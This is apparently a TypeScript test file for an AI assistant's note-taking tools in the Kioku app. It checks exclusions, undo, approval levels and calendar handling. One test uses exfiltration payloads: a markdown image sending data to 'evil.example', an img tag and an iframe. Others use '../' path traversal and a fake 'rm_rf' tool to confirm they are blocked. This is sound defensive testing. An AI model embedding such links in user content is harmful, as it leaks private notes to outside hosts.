import { test } from "node:test";
import assert from "node:assert/strict";
import { Kioku } from "../src/core/kioku.ts";
import { AssistantTools } from "../src/assistant/tools.ts";
import { SessionRegistry } from "../src/assistant/session.ts";
import { UndoStore } from "../src/assistant/undo.ts";
import { RoutineStore } from "../src/assistant/routines.ts";
import { AttachmentStore } from "../src/assistant/attachments.ts";
import { tmpVault } from "./helpers.ts";

async function setup(exclude: string[] = []) {
  const { root, cleanup } = tmpVault();
  const j = await Kioku.open({ root });
  const proj = await j.createProject("Kioku");
  const cocina = await j.createNote({ title: "Cocina", body: "receta de lentejas con [[Kioku]]" });
  await j.createNote({ title: "Secreto", folder: "Privado", body: "lentejas secretas" });
  const cap = await j.capture("Idea suelta de bandeja");
  const undo = new UndoStore(j);
  const tools = new AssistantTools(j, undo, { exclude });
  const s = new SessionRegistry().open();
  const call = async (name: string, args: unknown = {}) => {
    const r = await tools.call(s, name, args);
    return { ...r, json: r.isError ? null : JSON.parse(r.text) };
  };
  return { j, tools, undo, s, call, proj, cocina, cap, cleanup };
}

test("herramientas: search devuelve la nota encontrada", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const r = await call("search", { query: "lentejas" });
    assert.ok(!r.isError);
    assert.ok(r.json.some((h: { path: string }) => h.path === "Notas/Cocina.md"));
    j.close();
  } finally { cleanup(); }
});

test("herramientas: read_note devuelve el texto y lo anota en session.reads", async () => {
  const { j, call, s, cleanup } = await setup();
  try {
    const r = await call("read_note", { path: "Notas/Cocina.md" });
    assert.match(r.json.text, /receta de lentejas/);
    assert.ok(s.reads.has("Notas/Cocina.md"));
    j.close();
  } finally { cleanup(); }
});

test("herramientas: rutas inválidas devuelven isError sin lanzar", async () => {
  const { j, call, cleanup } = await setup();
  try {
    assert.equal((await call("read_note", { path: "../x.md" })).isError, true);
    assert.equal((await call("read_note", { path: "Notas/NoExiste.md" })).isError, true);
    j.close();
  } finally { cleanup(); }
});

test("herramientas: exclude oculta carpetas en search y bloquea read_note", async () => {
  const { j, call, cleanup } = await setup(["Privado/"]);
  try {
    const r = await call("search", { query: "lentejas" });
    assert.ok(r.json.every((h: { path: string }) => !h.path.startsWith("Privado/")));
    assert.equal((await call("read_note", { path: "Privado/Secreto.md" })).isError, true);
    const l = await call("list_notes", {});
    assert.ok(l.json.every((n: { path: string }) => !n.path.startsWith("Privado/")));
    j.close();
  } finally { cleanup(); }
});

test("herramientas: el resto de lecturas devuelven JSON válido", async () => {
  const { j, call, proj, cleanup } = await setup();
  try {
    assert.equal((await call("inbox")).json.length, 1);
    assert.ok(Array.isArray((await call("list_tasks")).json));
    assert.equal((await call("get_project", { path: proj.path })).json.project.title, "Kioku");
    assert.match((await call("today")).json.date, /^\d{4}-\d{2}-\d{2}$/);
    assert.ok((await call("neighbors", { path: "Notas/Cocina.md" })).json.outgoing.length >= 1);
    assert.ok(Array.isArray((await call("recent_activity", { days: 7 })).json));
    assert.ok(Array.isArray((await call("list_notes", { type: "project" })).json));
    j.close();
  } finally { cleanup(); }
});

test("herramientas: tool desconocida → isError y specs trae niveles", async () => {
  const { j, call, tools, cleanup } = await setup();
  try {
    const r = await call("rm_rf", {});
    assert.equal(r.isError, true);
    assert.match(r.text, /desconocida/i);
    const names = tools.specs().map((t) => t.name);
    for (const n of ["search", "read_note", "list_notes", "get_project", "today", "inbox", "list_tasks", "neighbors", "recent_activity"]) assert.ok(names.includes(n), n);
    assert.ok(tools.specs().every((t) => ["read", "auto", "approval"].includes(t.level)));
    j.close();
  } finally { cleanup(); }
});

test("herramientas: el catálogo del móvil oculta rutinas y adjuntos; el escritorio los conserva y los guards siguen rechazándolos en el móvil", async () => {
  const { root, cleanup } = tmpVault();
  const j = await Kioku.open({ root });
  try {
    const tools = new AssistantTools(j, new UndoStore(j), {
      routines: new RoutineStore(j.vault), attachments: new AttachmentStore(root),
    });
    const full = new Set(tools.specs("full").map((t) => t.name));
    const mobile = new Set(tools.specs("mobile").map((t) => t.name));
    for (const name of ["list_routines", "create_routine", "update_routine", "delete_routine", "read_attachment"]) {
      assert.ok(full.has(name), `el escritorio conserva ${name}`);
      assert.ok(!mobile.has(name), `el móvil no ve ${name}`);
    }
    for (const name of ["search", "read_note", "recall", "remember", "forget"]) assert.ok(mobile.has(name), `el móvil conserva ${name}`);
    const sess = new SessionRegistry().open("mobile");
    assert.equal((await tools.call(sess, "create_routine", { title: "M", prompt: "x", schedule: { every: "hours", hours: 1 } }, [])).isError, true);
    assert.equal((await tools.call(sess, "read_attachment", { id: "no-existe" }, [])).isError, true);
  } finally { j.close(); cleanup(); }
});

test("herramientas: cada llamada emite assistant.tool y queda como ai.action", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const seen: { kind: string; tool?: string; path?: string }[] = [];
    j.bus.on("change", (e) => { if (e.kind === "assistant.tool") seen.push(e); });
    await call("read_note", { path: "Notas/Cocina.md" });
    assert.equal(seen.length, 1);
    assert.equal(seen[0].tool, "read_note");
    assert.equal(seen[0].path, "Notas/Cocina.md");
    assert.equal(j.index.events({ kinds: ["ai.action"] }).length, 1);
    j.close();
  } finally { cleanup(); }
});

// ───────── escritura por niveles ─────────

test("escritura: create_task crea la tarea y devuelve undoId que la deshace", async () => {
  const { j, call, tools, cleanup } = await setup();
  try {
    const r = await call("create_task", { title: "Llamar a Ana", project: "Kioku", due: "2026-10-30", priority: 1 });
    assert.ok(!r.isError, r.text);
    assert.ok(r.undoId);
    const t = j.index.tasks().find((x) => x.title === "Llamar a Ana")!;
    assert.equal(t.projectTitle, "Kioku");
    assert.equal(t.due, "2026-10-30");
    assert.equal(t.priority, 1);
    await new UndoStore(j).undo(r.undoId!);
    assert.equal(j.index.tasks().some((x) => x.title === "Llamar a Ana"), false);
    assert.ok(tools.specs().find((x) => x.name === "create_task")!.level === "auto");
    j.close();
  } finally { cleanup(); }
});

test("escritura: set_task_status cambia el estado y Deshacer lo revierte", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const t = await call("create_task", { title: "Tarea X" });
    const path = j.index.tasks().find((x) => x.title === "Tarea X")!.path;
    const r = await call("set_task_status", { path, status: "done" });
    assert.equal(j.index.tasks().find((x) => x.path === path)!.status, "done");
    await new UndoStore(j).undo(r.undoId!);
    assert.equal(j.index.tasks().find((x) => x.path === path)!.status, "todo");
    assert.ok(t.undoId);
    j.close();
  } finally { cleanup(); }
});

test("escritura: set_props rechaza claves no permitidas y no modifica nada", async () => {
  const { j, call, cocina, cleanup } = await setup();
  try {
    const before = (await j.readNote(cocina.path)).text;
    const r = await call("set_props", { path: cocina.path, props: { id: "hack" } });
    assert.equal(r.isError, true);
    assert.equal((await j.readNote(cocina.path)).text, before);
    const ok = await call("set_props", { path: cocina.path, props: { priority: 2 } });
    assert.ok(!ok.isError);
    assert.equal(j.index.getNote(cocina.path)!.fm.priority, 2);
    j.close();
  } finally { cleanup(); }
});

test("escritura: sin límite de notas por consulta; todo queda con Deshacer y el trabajo se deshace entero", async () => {
  const { j, call, undo, s: sess, cleanup } = await setup();
  try {
    const paths: string[] = [];
    for (let i = 1; i <= 8; i++) paths.push((await j.createNote({ title: `N${i}`, body: "x\n" })).path);
    for (const p of paths) {
      const r = await call("set_props", { path: p, props: { priority: 3 } });
      assert.ok(r.json.undoId, r.text);
    }
    assert.equal((await j.proposals.list("pending")).length, 0, "ninguna propuesta");
    const done = await undo.undoSession(sess.id);
    assert.equal(done.length, 8);
    for (const p of paths) assert.equal(j.index.getNote(p)!.fm.priority, undefined);
    j.close();
  } finally { cleanup(); }
});

test("escritura: Notas/Importado/ ya no pide aprobación (se aplica con Deshacer)", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const n = await j.createNote({ title: "Vieja", folder: "Notas/Importado", body: "x\n" });
    const r = await call("append_to_note", { path: n.path, text: "algo" });
    assert.ok(r.json.undoId, r.text);
    assert.ok((await j.readNote(n.path)).text.includes("algo"));
    j.close();
  } finally { cleanup(); }
});

test("escritura: append_to_note solo añade al final y conserva el frontmatter", async () => {
  const { j, call, cocina, cleanup } = await setup();
  try {
    const before = (await j.readNote(cocina.path)).text;
    const r = await call("append_to_note", { path: cocina.path, text: "Idea nueva" });
    assert.ok(!r.isError, r.text);
    const after = (await j.readNote(cocina.path)).text;
    assert.ok(after.startsWith(before.trimEnd()));
    assert.match(after, /Idea nueva\n$/);
    assert.equal(j.index.getNote(cocina.path)!.fm.type, "note");
    j.close();
  } finally { cleanup(); }
});

test("escritura: convert_capture, add_checkpoint, add_decision y create_note", async () => {
  const { j, call, cap, proj, cleanup } = await setup();
  try {
    const c = await call("convert_capture", { path: cap.path, kind: "task" });
    assert.ok(!c.isError, c.text);
    assert.equal(j.vault.exists(cap.path), false);
    assert.ok(j.index.tasks().some((t) => t.title.includes("Idea suelta")));
    await new UndoStore(j).undo(c.undoId!);
    assert.equal(j.vault.exists(cap.path), true);
    assert.ok(!(await call("add_checkpoint", { project: "Kioku", text: "Dejé la API a medias" })).isError);
    assert.ok(!(await call("add_decision", { project: proj.path, text: "Usar Hermes" })).isError);
    const txt = (await j.readNote(proj.path)).text;
    assert.match(txt, /Dejé la API a medias/);
    assert.match(txt, /Usar Hermes/);
    const n = await call("create_note", { title: "Receta", body: "lentejas" });
    assert.ok(j.vault.exists(n.json.path));
    j.close();
  } finally { cleanup(); }
});

test("escritura: propose crea una propuesta pendiente (source assistant) sin tocar ficheros", async () => {
  const { j, call, cocina, cleanup } = await setup();
  try {
    const before = (await j.readNote(cocina.path)).text;
    const r = await call("propose", { title: "Borrar Cocina", rationale: "duplicada", ops: [{ op: "trash", path: cocina.path }] });
    assert.ok(!r.isError, r.text);
    const p = (await j.proposals.get(r.json.proposalId))!;
    assert.equal(p.status, "pending");
    assert.equal(p.source, "assistant");
    assert.equal((p.ops[0] as { before: string }).before.length > 0, true, "el servidor rellena before");
    assert.equal((await j.readNote(cocina.path)).text, before);
    assert.equal((await call("propose", { title: "x", rationale: "y", ops: [{ op: "trash", path: "../fuera.md" }] })).isError, true);
    assert.equal((await call("propose", { title: "x", rationale: "y", ops: [{ op: "rm", path: "Notas/a.md" }] })).isError, true);
    j.close();
  } finally { cleanup(); }
});

test("escritura: queda registrada como ai.action con su undoId", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const r = await call("create_note", { title: "Registro" });
    const ev = j.index.events({ kinds: ["ai.action"] }).find((e) => e.data.tool === "create_note")!;
    assert.equal(ev.data.undoId, r.undoId);
    j.close();
  } finally { cleanup(); }
});

test("herramientas: inbox anota las capturas cuyo texto se entrega en session.reads", async () => {
  const { j, call, s, cap, cleanup } = await setup();
  try {
    await call("inbox");
    assert.ok(s.reads.has(cap.path));
    j.close();
  } finally { cleanup(); }
});

test("mantenimiento: find_broken_links lista el enlace roto con su origen", async () => {
  const { j, call, cleanup } = await setup();
  try {
    await j.createNote({ title: "Con rotos", body: "ver [[No existe nada]] y [[Kioku]]" });
    const r = await call("find_broken_links");
    assert.ok(!r.isError, r.text);
    assert.deepEqual(r.json.map((b: { from: string; target: string }) => [b.from, b.target]), [["Notas/Con rotos.md", "No existe nada"]]);
    j.close();
  } finally { cleanup(); }
});

test("mantenimiento: find_broken_links respeta las carpetas excluidas", async () => {
  const { j, call, cleanup } = await setup(["Privado/"]);
  try {
    await j.createNote({ title: "Roto privado", folder: "Privado", body: "[[Fantasma]]" });
    assert.deepEqual((await call("find_broken_links")).json, []);
    j.close();
  } finally { cleanup(); }
});

test("mantenimiento: find_duplicates agrupa títulos iguales sin importar mayúsculas ni tildes", async () => {
  const { j, call, cleanup } = await setup();
  try {
    await j.createNote({ title: "Reunión", body: "a" });
    await j.createNote({ title: "reunion", folder: "Otra", body: "b" });
    const r = await call("find_duplicates");
    assert.equal(r.json.length, 1);
    assert.deepEqual(r.json[0].paths.sort(), ["Notas/Reunión.md", "Otra/reunion.md"]);
    j.close();
  } finally { cleanup(); }
});

test("mantenimiento: stale_projects respeta days y excluye proyectos al día", async () => {
  const { j, call, proj, cleanup } = await setup();
  try {
    assert.deepEqual((await call("stale_projects")).json, [], "recién creado no está parado con el umbral por defecto");
    const r = await call("stale_projects", { days: 0 });
    assert.deepEqual(r.json.map((p: { path: string }) => p.path), [proj.path]);
    assert.equal(typeof r.json[0].idleDays, "number");
    j.close();
  } finally { cleanup(); }
});

test("exclude: today, list_tasks y get_project no filtran nada de carpetas excluidas", async () => {
  const { j, call, proj, cleanup } = await setup(["Privado/"]);
  try {
    const t = await j.createNote({ title: "Tarea secreta", folder: "Privado", type: "task", fm: { status: "todo", due: "2000-01-01", priority: 1, project: "[[Kioku]]" } });
    assert.ok(j.index.getNote(t.path), "la tarea existe en el índice");
    for (const [name, args] of [["today", {}], ["list_tasks", {}], ["get_project", { path: proj.path }]] as const) {
      const r = await call(name, args);
      assert.ok(!r.isError, r.text);
      assert.ok(!r.text.includes("Privado/") && !r.text.includes("Tarea secreta"), `${name} filtra la carpeta excluida: ${r.text.slice(0, 300)}`);
    }
    j.close();
  } finally { cleanup(); }
});

test("escritura: texto con enlaces o imágenes externas va a propuesta (exfiltración)", async () => {
  const { j, call, cocina, cleanup } = await setup();
  try {
    const before = (await j.readNote(cocina.path)).text;
    for (const text of ["![x](https://evil.example/?d=secreto)", "<img src=//evil/x>", "<iframe src=x>"]) {
      const r = await call("append_to_note", { path: cocina.path, text });
      assert.ok(!r.isError, r.text);
      assert.equal(r.json.escalated, true, text);
    }
    assert.equal((await j.readNote(cocina.path)).text, before);
    const ok = await call("append_to_note", { path: cocina.path, text: "ver [[Kioku]] y https://ejemplo.org/receta" });
    assert.ok(ok.json.undoId, "texto normal y enlaces que solo se abren al pulsar siguen siendo automáticos");
    j.close();
  } finally { cleanup(); }
});

test("escritura: llamadas en paralelo se aplican todas, de una en una", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const rs = await Promise.all(Array.from({ length: 9 }, (_, i) => call("create_note", { title: `Paralela ${i}` })));
    assert.equal(rs.filter((r) => r.json?.undoId).length, 9);
    j.close();
  } finally { cleanup(); }
});

test("escritura: si apply falla a medias, queda registro de Deshacer de lo que sí cambió", async () => {
  const { j, call, tools, cap, cleanup } = await setup();
  try {
    const real = j.convertCapture.bind(j);
    (j as any).convertCapture = async (p: string, k: "task" | "note") => {
      await j.setProps(p, { status: "todo" }); // cambia el fichero…
      throw new Error("fallo simulado al mover"); // …y falla antes de terminar
    };
    const r = await call("convert_capture", { path: cap.path, kind: "task" }).catch((e) => ({ threw: e }));
    (j as any).convertCapture = real;
    assert.ok("threw" in r || r.isError);
    const rec = (await new UndoStore(j).list()).find((x) => x.tool === "convert_capture");
    assert.ok(rec, "hay registro de la acción a medias");
    await new UndoStore(j).undo(rec.id);
    assert.ok(!(await j.readNote(cap.path)).text.includes("status: todo"));
    void tools;
    j.close();
  } finally { cleanup(); }
});

// ───────── calendario ─────────

test("calendario: create_event crea el evento, list_events lo devuelve y Deshacer lo quita", async () => {
  const { j, call, tools, cleanup } = await setup();
  try {
    const r = await call("create_event", { title: "Dentista", start: "2026-11-05T17:00", end: "2026-11-05T18:00" });
    assert.ok(!r.isError, r.text);
    assert.ok(r.undoId);
    assert.equal(tools.specs().find((x) => x.name === "create_event")!.level, "auto");
    assert.equal(tools.specs().find((x) => x.name === "list_events")!.level, "read");
    const l = await call("list_events", { from: "2026-11-05", to: "2026-11-05" });
    assert.deepEqual(l.json.map((e: { title: string; start: string; end: string }) => [e.title, e.start, e.end]), [["Dentista", "2026-11-05T17:00", "2026-11-05T18:00"]]);
    await new UndoStore(j).undo(r.undoId!);
    const after = await call("list_events", { from: "2026-11-05", to: "2026-11-05" });
    assert.deepEqual(after.json, []);
    j.close();
  } finally { cleanup(); }
});

test("calendario: create_event rechaza un fin anterior al inicio y no escribe nada", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const r = await call("create_event", { title: "Mal", start: "2026-11-05T18:00", end: "2026-11-05T17:00" });
    assert.ok(r.isError);
    assert.deepEqual((await call("list_events", { from: "2026-11-05", to: "2026-11-05" })).json, []);
    j.close();
  } finally { cleanup(); }
});

test("calendario: list_events no revela proyectos ni tareas de carpetas excluidas", async () => {
  const { j, call, cleanup } = await setup(["Privado/"]);
  try {
    const t = await j.createNote({ title: "Tarea secreta", type: "task", folder: "Privado", fm: { status: "todo" } });
    await j.calendar.create({ id: "evento-privado-1", title: "Reunión", kind: "event", start: "2026-11-06T10:00", end: "2026-11-06T11:00", taskPath: t.path });
    const l = await call("list_events", { from: "2026-11-06", to: "2026-11-06" });
    assert.equal(l.json.length, 1);
    assert.equal(l.json[0].taskPath, null);
    assert.doesNotMatch(l.text, /Tarea secreta|Privado/);
    j.close();
  } finally { cleanup(); }
});

test("escritura: convert_capture acepta título, etiquetas y fecha (Kio ordena «Sin organizar» con nombres claros) y se deshace entero", async () => {
  const { j, call, cleanup } = await setup();
  try {
    const cap = await j.capture("llamar al dentista el jueves para la revisión");
    const c = await call("convert_capture", { path: cap.path, kind: "task", title: "Llamar al dentista", tags: ["salud"], due: "2026-11-19" });
    assert.ok(!c.isError, c.text);
    assert.equal(c.json.path, "Tareas/Llamar al dentista.md");
    const t = j.index.getNote("Tareas/Llamar al dentista.md")!;
    assert.equal(t.type, "task");
    assert.deepEqual(t.tags, ["salud"]);
    assert.match((await j.readNote(t.path)).text, /due: 2026-11-19/);
    assert.match((await j.readNote(t.path)).text, /llamar al dentista el jueves/, "el texto del usuario se conserva tal cual");
    await new UndoStore(j).undo(c.undoId!);
    assert.equal(j.vault.exists(cap.path), true);
    assert.equal(j.vault.exists("Tareas/Llamar al dentista.md"), false);

    const idea = await j.capture("las ideas buenas llegan caminando");
    const n = await call("convert_capture", { path: idea.path, kind: "note", title: "Caminar para pensar", tags: ["ideas", "hábitos"] });
    assert.equal(n.json.path, "Notas/Caminar para pensar.md");
    assert.deepEqual(j.index.getNote(n.json.path)!.tags, ["ideas", "hábitos"]);
    assert.ok((await call("convert_capture", { path: (await j.capture("x")).path, kind: "note", due: "mañana" })).isError, "fecha inválida");
    j.close();
  } finally { cleanup(); }
});

test("herramientas: related_notes sugiere notas afines sin enlazar y respeta las exclusiones", async () => {
  const { j, call, cleanup } = await setup(["Privado/"]);
  try {
    await j.createNote({ title: "Legumbres", body: "Guiso de lentejas y garbanzos, receta de la abuela" });
    const r = await call("related_notes", { path: "Notas/Legumbres.md" });
    assert.ok(!r.isError, r.text);
    const paths = r.json.map((x: { path: string }) => x.path);
    assert.ok(paths.includes("Notas/Cocina.md"), "comparte lentejas y receta");
    assert.ok(paths.every((p: string) => !p.startsWith("Privado/")), "lo excluido no aparece");
    assert.ok(r.json[0].shared.length >= 1);
    assert.equal((await call("related_notes", { path: "Privado/Secreto.md" })).isError, true);
    j.close();
  } finally { cleanup(); }
});

test("prioridad: create_task y set_props aceptan «alta | media | baja» y la guardan como 1, 2 o 3; los números siguen valiendo", async () => {
  const { j, call, tools, cleanup } = await setup();
  try {
    const spec = tools.specs().find((x) => x.name === "create_task")!;
    const prio = (spec.inputSchema as { properties: Record<string, { enum?: string[]; description?: string }> }).properties.priority;
    assert.deepEqual(prio.enum, ["alta", "media", "baja"]);
    for (const [given, saved] of [["alta", 1], ["Media", 2], ["baja", 3], [1, 1], ["3", 3]] as const) {
      const r = await call("create_task", { title: `Tarea ${given}`, priority: given });
      assert.ok(!r.isError, r.text);
      assert.equal(j.index.getNote(r.json.path)!.fm.priority, saved, String(given));
    }
    const bad = await call("create_task", { title: "Rara", priority: "altísima" });
    assert.equal(bad.isError, true);
    assert.match(bad.text, /alta, media o baja/);
    const t = (await call("create_task", { title: "Cambiar" })).json.path;
    assert.ok(!(await call("set_props", { path: t, props: { priority: "alta" } })).isError);
    assert.equal(j.index.getNote(t)!.fm.priority, 1);
    assert.ok(!(await call("set_props", { path: t, props: { priority: 2 } })).isError);
    assert.equal(j.index.getNote(t)!.fm.priority, 2);
    assert.match(tools.specs().find((x) => x.name === "set_props")!.description, /priority.*alta, media o baja/);
    j.close();
  } finally { cleanup(); }
});

test("create_database: el esquema distingue el título de cada fila de las columnas que pide el usuario", async () => {
  const { j, tools, call, cleanup } = await setup();
  try {
    const spec = tools.specs().find((x) => x.name === "create_database")!;
    const props = (spec.inputSchema as { properties: Record<string, { description?: string; items?: { description?: string } }> }).properties;
    assert.match(spec.description, /title.*nombre de cada fila/i);
    assert.match(props.properties.description ?? "", /columnas que nombre el usuario.*aunque parezca el título/i);
    assert.match(props.columns.description ?? "", /"title"/);
    assert.match(props.rows.items?.description ?? "", /title: el nombre de la fila/);
    // Lo que pide el usuario («concepto, importe y categoría») queda como columnas reales, además del título.
    const r = await call("create_database", { name: "Gastos", properties: { Concepto: { type: "text" }, Importe: { type: "number" } }, columns: ["title", "Concepto", "Importe"] });
    assert.ok(!r.isError, r.text);
    const fm = j.index.getNote(r.json.path)!.fm as { properties: Record<string, unknown> };
    assert.deepEqual(Object.keys(fm.properties), ["Concepto", "Importe"]);
    j.close();
  } finally { cleanup(); }
});

test("add_decision sin proyecto: va al registro general, se deshace entero y se lista con su conversación", async () => {
  const { j, call, s, proj, cleanup } = await setup();
  const { DECISIONS_NOTE, listDecisions, parseDecisionLine } = await import("../src/core/decisions.ts");
  s.conversation = "c-decisiones";
  try {
    const first = await call("add_decision", { text: "Las reuniones viven en Meetings/" });
    assert.ok(!first.isError, first.text);
    assert.equal(first.json.path, DECISIONS_NOTE);
    await new UndoStore(j).undo(first.undoId!);
    assert.equal(j.vault.exists(DECISIONS_NOTE), false, "deshacer quita el registro recién creado");

    assert.ok(!(await call("add_decision", { text: "Las reuniones viven en Meetings/" })).isError);
    assert.ok(!(await call("add_decision", { project: "", text: "Kio responde en español" })).isError);
    assert.ok(!(await call("add_decision", { project: proj.path, text: "Usar SQLite" })).isError);
    await j.addDecision(proj.path, "Decidido a mano"); // desde la ficha del proyecto, sin conversación
    assert.ok((await call("add_decision", { text: "  " })).isError);

    const general = (await j.readNote(DECISIONS_NOTE)).text;
    assert.match(general, /## Decisiones\n- \d{4}-\d{2}-\d{2} \d{2}:\d{2} — Las reuniones viven en Meetings\/\n- .* — Kio responde en español\n/);

    const list = listDecisions(j.index);
    assert.deepEqual(list.map((d) => [d.text, d.project, d.sessionId]), [
      ["Decidido a mano", "Kioku", null],
      ["Usar SQLite", "Kioku", s.conversation],
      ["Kio responde en español", null, s.conversation],
      ["Las reuniones viven en Meetings/", null, s.conversation],
    ]);
    assert.ok(list.every((d) => d.date && d.time), "fecha y hora en todas");
    assert.deepEqual(listDecisions(j.index, (p) => p === DECISIONS_NOTE).map((d) => d.text), ["Decidido a mano", "Usar SQLite"]);
    assert.deepEqual(parseDecisionLine("Sin fecha"), { date: null, time: null, text: "Sin fecha" });
    j.close();
  } finally { cleanup(); }
});

test("add_decision: una decisión de varias líneas queda en una sola entrada y conserva su conversación", async () => {
  const { j, call, s, proj, cleanup } = await setup();
  const { listDecisions } = await import("../src/core/decisions.ts");
  s.conversation = "c-lineas";
  try {
    assert.ok(!(await call("add_decision", { text: "Una\n## Otra sección\ntexto" })).isError);
    assert.ok(!(await call("add_decision", { project: proj.path, text: "Dos\nlíneas" })).isError);
    assert.deepEqual(listDecisions(j.index).map((d) => [d.text, d.sessionId]).sort(), [["Dos líneas", "c-lineas"], ["Una ## Otra sección texto", "c-lineas"]]);
    j.close();
  } finally { cleanup(); }
});
